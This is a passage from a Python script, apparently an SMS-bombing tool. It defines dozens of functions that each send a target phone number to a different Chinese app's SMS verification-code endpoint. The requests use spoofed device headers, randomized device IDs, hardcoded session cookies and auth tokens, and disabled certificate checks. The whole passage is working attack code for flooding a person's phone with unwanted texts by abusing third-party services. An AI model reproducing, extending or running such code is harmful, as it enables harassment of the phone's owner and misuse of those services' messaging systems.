        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_113_app_api_fengchaojianzhi(phone):
    import time
    import random
    url = 'https://app-api.fengchaojianzhi.com/user/auth/sms/send'

    def v2(k):
        return ''.join(random.choices('ABCDEF0123456789', k=k))

    def v3(k):
        return ''.join(random.choices('abcdef0123456789', k=k))

    def v4(k):
        return ''.join(random.choices('abcdef0123456789-', k=k))
    headers = {'User-Agent': 'com.bljz.smj/1.4.4 (Android 36; PJE110_16.0.3.500(CN01); build:28) oem/OnePlus model/PJE110 screen/1080*2376/3.0', 'Accept': 'application/json', 'Content-Type': 'application/json', 'x-dev-brand': 'oneplus', 'x-os-version': '16', 'x-os-type': 'android', 'x-oaid': v2(32), 'x-dev-name': 'OnePlus PJE110', 'x-app-platform': '24', 'x-timezone': '+08:00', 'x-pkg-sc': 'oppo', 'x-android-id': v3(16), 'x-channel': 'oppo', 'x-device-id': v3(32), 'x-dev-network': 'wifi', 'x-trace-id': v4(36), 'x-app-version': '1.4.4', 'x-dev-model': 'PJE110', 'x-language': 'zh_CN', 'x-platform': 'app', 'Host': 'app-api.fengchaojianzhi.com'}
    payload = {'phone': phone, 'type': 'login', 'channel': 'android'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_114_apigateway_taipingtongren(phone):
    import time
    import random
    request_id = 'req_' + ''.join(random.choices('abcdef0123456789', k=12))
    url = f'https://apigateway.taipingtongren.com/appServer/user/login/sms?xRequestId={request_id}'
    headers = {'Host': 'apigateway.taipingtongren.com', 'x-request-id': request_id, 'charset': 'utf-8', 'app_version': 'V2', 'accept-language': 'en', 'User-Agent': 'Mozilla/5.0 (Linux; Android 16; V2408A Build/BP2A.250605.031.A3_V0101L50; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/1222 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.25.38950 NetType/WIFI Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'source': 'weapp', 'token': '[object Null]', 'uid': '[object Null]', 'x-current-page': 'pages/login/phone', 'mp-app-id': 'wx6e00071282287075', 'partner_id': 'tptr', 'x-client-id': '751f305444267415', 'service': 'taiping-app', 'content-type': 'application/json', 'app_id': 'wx6e00071282287075', 'Referer': 'https://servicewechat.com/wx6e00071282287075/280/page-frame.html'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_115_pay_youtonwangluo(phone):
    url = 'https://pay.youtonwangluo.cn/app/noToken/getVerifiedCode'
    headers = {'Host': 'pay.youtonwangluo.cn', 'charset': 'utf-8', 'User-Agent': '1', 'content-type': 'application/x-www-form-urlencoded', 'Referer': 'https://servicewechat.com/wx88cbdb89891347e3/27/page-frame.html'}
    data = {'phone': phone, 'type': '1'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_116_union_dzafc(phone):
    url = 'https://union.dzafc.cn:8090/api/user/sendOTP'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/WIFI Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'authorization': '', 'content-type': 'application/json;charset=UTF-8', 'Referer': 'https://servicewechat.com/wxe9003199ad8f2b16/6/page-frame.html'}
    payload = {'userId': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_117_po_api_hnjxqh(phone):
    url = 'https://po-api.hnjxqh.com/pop/po/login/sendCode'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36'}
    params = {'mobile': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_118_cqjjb(phone):
    url = 'https://api.cqjjb.cn/api/user/v2/common/sendCode'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/4G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json', 'token': '', 'Referer': 'https://servicewechat.com/wxf9f56c27e6f577db/27/page-frame.html'}
    payload = {'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_119_gateway_smartzone(phone):
    url = 'https://gateway.smartzone.fjszws.cn:27002/auth/sendSms'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/WIFI Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json;charset=UTF-8', 'Referer': 'https://servicewechat.com/wx63a08dfae51259c8/93/page-frame.html'}
    payload = {'phone': phone, 'type': 4}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_120_mallapp_henankejia(phone):
    url = 'https://mallapp.henankejia.com/app-api/member/auth/send-sms-code'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/4G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json;charset=UTF-8', 'terminal': '10', 'platform': 'WechatMiniProgram', 'tenant-id': '1', 'accept': '*/*', 'Referer': 'https://servicewechat.com/wx3d1c105e19b69221/49/page-frame.html'}
    payload = {'mobile': phone, 'scene': 1}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_121_pss_txffp(phone):
    import json
    url = 'https://pss.txffp.com/pss/app/common/wxaapi'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/4G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'x-app-ver': '1.2.10.1', 'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'Referer': 'https://servicewechat.com/wx9040bb0d3f910004/139/page-frame.html'}
    v = json.dumps({'cmd': 'REGISTER', 'mobile': phone, 'channel': 'PIAOGEN', 'ticketId': ''})
    data = {'type': 'VALIDCODE', 'jsonStr': v}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_122_apikfscetc_scjtonline(phone):
    url = 'https://apikfscetc.scjtonline.cn/etc-pubapi/sms/send'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/5G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/x-www-form-urlencoded', 'Referer': 'https://servicewechat.com/wx27a57fc3627c3717/184/page-frame.html'}
    data = {'signature': '123', 'phone': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_123_qtzl_etcjz(phone):
    url = 'https://qtzl.etcjz.cn/newProd/prod/iaw/portal/sendCode'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/5G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json;charset=UTF-8', 'access-token': '', 'Referer': 'https://servicewechat.com/wx008c60533388527a/404/page-frame.html'}
    payload = {'loginSource': '69af303ba2eb4608a099163f0d2a5dbd', 'accessToken': '', 'customerId': '', 'mobile': phone, 'businessType': 0}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_124_kaixin_anxinxue(phone):
    url = 'https://kaixin.anxinxue.com/api/axu/user/sendSms'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/2120 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.20.38525 NetType/5G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/x-www-form-urlencoded', 'Referer': 'https://servicewechat.com/wxaf599a91cadaee48/107/page-frame.html'}
    data = {'mobile': phone, 'smsCode': 'REGISTER'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_125_pss_txffp(phone):
    import json
    url = 'https://pss.txffp.com/pss/app/common/wxaapi'
    headers = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/2120 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.20.38525 NetType/5G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'x-app-ver': '1.2.10.1', 'content-type': 'application/x-www-form-urlencoded;charset=UTF-8', 'Referer': 'https://servicewechat.com/wxaf98c6c7c1babab4/67/page-frame.html'}
    v = json.dumps({'cmd': 'REGISTER', 'mobile': phone, 'channel': 'PIAOGEN', 'ticketId': ''})
    data = {'type': 'VALIDCODE', 'jsonStr': v}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_126_jijindou(phone):
    url = 'https://www.jijindou.com/api/v1/accounts/register'
    headers = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.jijindou.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'SERVERCORSID=b4711225ca906325899b7da6c21b3732|1784216255|1784216252; SERVERID=b4711225ca906325899b7da6c21b3732|1784216255|1784216252', 'X-Device-Identifier': 'GSM:IMEI=null', 'X-Device-Model': 'iPA2375', 'X-Device-Name': 'vivo', 'X-Device-Version': 'Android 14', 'X-App-Version': '7.3.2', 'X-Pkg-Store': 'vivo', 'X-Push-Alias': '6d00c44fca1a3d8ae99ed52c73aa0d89', 'X-Push-Rid': '170976fa8bac97b8f71', 'User-Agent': 'Fund/7.3.2(vivoiPA2375; Android 14 vivo)', 'X-Device-Info': 'null|Android|7.3.2|GSM:IMEI=null|vivo-iPA2375|14|MOBILE|325a3dd775ccd815|6d00c44fca1a3d8ae99ed52c73aa0d89|ae10817d-d2e3-38a8-bf3f-2287775ec58b|'}
    data = {'mobile_phone': phone, 'bound_device': 'true'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_127_95598_csg(phone):
    url = 'https://95598.csg.cn/mp/ucs/ma/component/common/sendMsgValidation'
    headers = {'content-type': 'application/json', 'x-auth-token': '86F9DBA192DAB82DEC2C3E0D1AA348B2', 'channelcode': '4', 'X-Tingyun': 'c=A|jINjlHhHPkA;', 'Accept-Charset': 'UTF-8', 'referer': 'https://0000000000000111.95598.csg.cn/0000000000000111/1.0.32.0/index.html#/pages/index/index', 'Cookie': 'route=195d7d43be3a20c5ee27b54170508237; AlteonP=CM1cAj6lWgpWBDJRUQXrfw$$; AlteonP=CQdBIT6lWgrC1bsdAZsQUg$$; CAMSID=86F9DBA192DAB82DEC2C3E0D1AA348B2', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/105.0.5195.148 MYWeb/0.11.0.250728104400 UWS/3.22.2.9999 UCBS/3.22.2.9999_220000000000 Safari/537.36 AlipayDefined AriverApp(mPaaSClient/10.2.8) MiniProgram Language/zh-Hans', 'X-Tingyun-Id': '4gA5HRiCw8g;c=2;r=450655788;', 'Host': '95598.csg.cn', 'Connection': 'Keep-Alive'}
    payload = {'phoneNumber': phone, 'vcType': '1'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_128_bhci(phone):
    url = 'https://api.bhci.org.cn/reg/SendPhoneSms'
    headers = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.bhci.org.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.5.0'}
    data = {'userphone': phone, 'type': '1'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_129_qdjk(phone):
    url = 'https://m.qdjk.cn/opm-account/api/v2/auth/sms/send'
    headers = {'platform': '2', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'm.qdjk.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobile': phone, 'type': 1, 'code': 'uh@PPVEQ^AlER'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_130_qmbabys(phone):
    url = 'https://qmbabys.com/api/Sms/send'
    headers = {'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'qmbabys.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'url': 'Sms%2Fsend', 'method': 'post', 'mobile': phone, 'event': 'login', 'comefrom': 'app', 'timestamp': '1784626924', 'userid': 'undefined', 'randnum': '', 'apitoken': '', 'versioncode': '348', 'wgtversion': '3.4.8'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_131_doctorbella(phone):
    url = 'https://api.doctorbella.cn/ai-companion/member/login/code'
    headers = {'Accept': 'application/json, text/plain, */*', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'api.doctorbella.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobile': f'+86{phone}', 'version': '1.1.12', 'extension': {'platform': 'android', 'terminal': 'vivo-14', 'uniPlatform': 'app', 'oaid': '97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d'}}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_132_finance_sina(phone):
    url = f'https://app.finance.sina.com.cn/user/phone/sendsms?phone={phone}&chwm=34050_0001&wm=b122&from=7049995012&aid=&deviceid=fc04276cb40a6efe&version=10.6.0.1'
    headers = {'not_cache_flag': 'true', 'User-Agent': 'sinafinance__10.6.0.1__android__fc04276cb40a6efe__14__vivo+iPA2375', 'SN-REQID': '1784637824669b517e6f83040', 'Host': 'app.finance.sina.com.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_133_v3_wufazhuce(phone):
    url = 'http://v3.wufazhuce.com:8000/api/super/sms/send'
    params = {'channel': 'google', 'mobile': phone, 'sign': '6b9f927f572415e510f767691f1e73aa', 'type': '2', 'version': '5.5.2', 'uuid': '2ec5c8d6e6bb534a5a9e2e393b475d7b5', 'platform': 'android'}
    headers = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'v3.wufazhuce.com:8000', 'Connection': 'Keep-Alive', 'User-Agent': 'android-async-http/2.0 (http://loopj.com/android-async-http)', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone, 'type': '2'}
    try:
        return requests.post(url, params=params, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_134_cbc_iuoooo(phone):
    url = 'https://cbc.iuoooo.com/Jinher.AMP.CBC.SV.UserSV.svc/AccountGenAuthCodePhoneWithAppId'
    headers = {'Cache-Control': 'max-age=5', 'ApplicationContext': 'eyJFbXBsb3llZUlkIjoiMDAwMDAwMDAtMDAwMC0wMDAwLTAwMDAtMDAwMDAwMDAwMDAwIiwiTG9naW5DdXJyZW50Q3VsdHVyZSI6MCwiTG9naW5EZXBhcnRtZW50IjoiMDAwMDAwMDAtMDAwMC0wMDAwLTAwMDAtMDAwMDAwMDAwMDAwIiwiTG9naW5PcmciOiIwMDAwMDAwMC0wMDAwLTAwMDAtMDAwMC0wMDAwMDAwMDAwMDAiLCJMb2dpblRlbmFudElkIjoiMDAwMDAwMDAtMDAwMC0wMDAwLTAwMDAtMDAwMDAwMDAwMDAwIiwiTG9naW5UaW1lIjoiL0RhdGUoMTc4NDg4MDc4MDU1MyswODAwKS8iLCJMb2dpblVzZXJDb2RlIjoiZmZmZmZmZmYtZThjNy1kNTM3LWZmZmYtZmZmZmVmMDVhYzRhQDAyOjAwOjAwOjAwOjAwOjAwIiwiTG9naW5Vc2VySUQiOiJmZDc1ZjBmYi04MGFhLTQyNjUtYjYzMy1lYzY5N2EyMDZjYTIiLCJTZXNzaW9uSUQiOiI2YzhhMTkwNy0xMzJiLTRkY2MtYjY5Yi1iMGE0M2U5NmZhMWUifQ==', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'cbc.iuoooo.com', 'User-Agent': 'okhttp/3.10.0'}
    payload = {'GenAuthCodeType': 0, 'changeAccountDTO': {'AppId': '95c16a72-86ff-41fb-b09a-01680dad71d7', 'AreaCode': '', 'GenAuthCodeType': 3, 'NewAccount': phone}}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_135_sso_gzygxy(phone):
    url = 'https://sso.gzygxy.com/verify-code/get'
    headers = {'user-agent': 'Dart/2.17 (dart:io)', 'version': '383', 'app-code': 'android-user', 'host': 'sso.gzygxy.com', 'content-type': 'application/json; charset=utf-8'}
    payload = {'param': {'mobile': phone, 'existUserVerify': not True}, 'type': 'SMS_VERIFY_CODE_V3'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_136_limaocx(phone):
    url = 'https://api.limaocx.com/api/pass/common/idCode/send'
    headers = {'Cookie': 'acw_tc=781bad3e17851252178132576e4439766c80528af257b5bb8a7ec9a518ff43', 'APPID': '10202', 'X-Client-Appid': '10202', 'appVersion': '2000700', 'deviceVersion': 'vivo-vivo-iPA2375-14', 'deviceToken': '61f9dd64930550e3', 'deviceType': '1', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.limaocx.com', 'User-Agent': 'okhttp/3.11.0'}
    data = {'type': '1', 'mobile': phone, 'sign': '0F50D644121281B25CE5F5519A3B35BA', 'appid': 'c543eae4aa0a49fdab3ed761f6345001', 'noncestr': str(int(time.time() * 1000))}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_137_yalanguoji(phone):
    url = 'https://api.yalanguoji.com/shop/api/sendSms'
    headers = {'Accept': 'text/json', 'platform': 'App', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'api.yalanguoji.com', 'Cookie': 'PHPSESSID=6a87bf09358509b5208bbb1a6344fead'}
    payload = {'mobile': phone, 'event': 'smsRegister'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_138_app_v4_ybm100(phone):
    url = 'https://app-v4.ybm100.com/app/registerSendMsmMsgCode'
    headers = {'isKa': '0', 'patchVersion': '0', 'deviceId': 'ffffffff-e8c7-d537-ffff-ffffca16fd27', 'version': '12818', 'token': '', 'terminalType': '1', 'User-Agent': 'YaoBangMang/12.8.18 Dalvik/2.1.0 (Linux; U; Android 14; iPA2375 Build/UP1A.231005.007)', 'wToken': '0003_9FA817D9BF386D40AB50104CEFF78419B7D8EB5ED6EEE8543796FC4F8266F610C6162F4FB9C77A3CDEE27D4D89B772198DE5CD23CF720RhKf6yK5kWFLkx7RQDe0kolnXzVk+0MaoZwffOqaFYISNBt1ycQTgNTHh1ZsGo+4erxTqwfRQdvRiL2FF4tS50m73Wn0zi1SQ/uicLYh44g9ErbtpphQODkE/r5laj/P/R0o4bTLSrBRtc6qSEdRPaY6mNdlnEM7B+R6ZIn1N92rCO/pEZXiZ6pibyrzrdIbPSs8eIkfb3EeQcRPa6Wli0Tc0ftnEPn0GN4tcCbp3cbBaBIaqZzI3P8p6xSNN4QZ1XTpjUXuvRS4mZ8+upCUcDR9UBOKdBo+Nr2AcB+ART28yUenc9iLirmPzVpfcTMu04KDAtlZ69ZCgGDLUlBmohPcfW650dfw08XsMm9QjI=_fHx8', 'ali_sign_whash': '196ad720c63fd738e736f4aecf3daac2fa3647f99b39f1be383bfc80a062a8b0', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'app-v4.ybm100.com'}
    data = {'timestamp': str(int(time.time() * 1000)), 'mobileNumber': phone, 'merchantId': ''}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_139_gateway_cbyyk(phone):
    url = 'https://gateway.cbyyk.com/member/sms/send/code'
    headers = {'Authorization': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'gateway.cbyyk.com'}
    payload = {'mobile': phone, 'type': '1'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_140_tcapp_chuangyinzi(phone):
    url = 'http://tcapp.chuangyinzi.com/api/code/getcode'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'Accept-Language': 'zh-CN,zh;q=0.8', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'tcapp.chuangyinzi.com', 'Connection': 'Keep-Alive'}
    data = {'appType': '2', 'appVersion': '3.2.4', 'phone': phone, 'codeType': '0'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_141_gateway_tangke2023(phone):
    url = 'https://gateway.tangke2023.com/gateway/tangk-user/sms/getVerifyCode'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'Dart/3.9 (dart:io)', 'system': 'Android', 'version': '2.3.2', 'model': 'prd', 'channel': 'vivo', 'authorization': '', 'content-type': 'application/json', 'Host': 'gateway.tangke2023.com', 'Connection': 'Keep-Alive'}
    payload = {'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_142_robopoet(phone):
    url = 'https://app.robopoet.com/api/v1/users/send-code'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/5.4.0', 'deviceType': 'vivo_iPA2375', 'appVersion': '1.2.42', 'channel': 'vivo', 'ua': 'Dalvik/2.1.0 (Linux; U; Android 14; iPA2375 Build/UP1A.231005.007)', 'locale': 'zh', 'deviceId': '', 'platform': 'android', 'authorization': '', 'osVersion': '34', 'appLocation': 'Asia/Shanghai', 'refresh-token': '', 'oaid': '', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'app.robopoet.com', 'Connection': 'Keep-Alive'}
    payload = {'account': phone, 'countryCode': '86'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_143_hxj_hhsyl(phone):
    url = 'https://hxj.hhsyl.com/cofoe/app/api/sendVerificationCode'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'requestSource': 'internal', 'X-Access-Token': '', 'X-Locale-Lang': 'zh-Hans', 'Content-Type': 'application/json', 'Host': 'hxj.hhsyl.com', 'Connection': 'Keep-Alive'}
    payload = {'phone': phone, 'smsMode': 1, 'language': 'zh-Hans'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_144_mall_api_linqi0518(phone):
    url = 'https://mall-api.linqi0518.cn/mall/api/appLogin/sms'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Channel-Source': '2', 'bizPlatform': '2', 'osType': 'Android', 'App-Version': '5.27', 'version': '5.27', 'App-Version-Code': '1036', 'Content-Type': 'application/json', 'Host': 'mall-api.linqi0518.cn', 'Connection': 'Keep-Alive'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_145_tanwan(phone):
    import time
    url = f'http://www.tanwan.com/api/reg_json_2019.php?act=3&phone={phone}&callback=jQuery112003247368730630804_{int(time.time() * 1000)}&_={int(time.time() * 1000)}'
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36'}
    try:
        return requests.get(url, headers=headers, timeout=10)
    except:
        pass

def ep_146_njzmpai(phone):
    url = 'http://www.njzmpai.com/prod-api/common/auth/sendPhoneVerificationCode'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'www.njzmpai.com', 'Connection': 'Keep-Alive'}
    params = {'phone': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_147_superlion(phone):
    import time
    url = 'https://api.superlion.net/api/member/send-code'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.1', 'version': '2.0.5.0', 'request_time': str(int(time.time() * 1000)), 'platform': 'android', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.superlion.net', 'Connection': 'Keep-Alive'}
    data = {'mobile': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_148_ac18pro_icamra(phone):
    url = 'https://ac18pro.icamra.com/api/users/account/captcha'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.8', 'Authorization': 'fcz4wo9mxt115h7kxybcv148xhzsfcwl', 'AnjClientInfo': '{"clientLanguage":"zh-CN","clientVersion":"5.2.4","clientKind":"Android"}', 'Content-Type': 'application/json;charset=utf-8', 'Host': 'ac18pro.icamra.com', 'Connection': 'Keep-Alive'}
    params = {'action': 'REGISTER'}
